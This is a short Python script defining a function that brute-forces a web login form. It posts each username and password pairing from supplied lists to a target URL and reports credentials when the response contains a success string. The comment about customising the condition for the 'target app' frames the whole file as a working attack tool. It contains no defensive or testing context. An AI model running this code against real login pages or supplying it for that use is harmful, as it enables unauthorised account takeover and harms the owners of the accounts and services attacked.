import requests

def brute_force_login(url, username_field, password_field, user_list, pass_list):
    for user in user_list:
        for password in pass_list:
            data = {username_field: user, password_field: password}
            try:
                response = requests.post(url, data=data, timeout=5)
                # Customize this condition based on target app response
                if "login successful" in response.text.lower():
                    print(f"[+] Credentials found! {user}:{password}")
                    return user, password
            except requests.RequestException as e:
                print(f"[ERROR] Request failed: {e}")
    print("[-] No valid credentials found.")
    return None, None
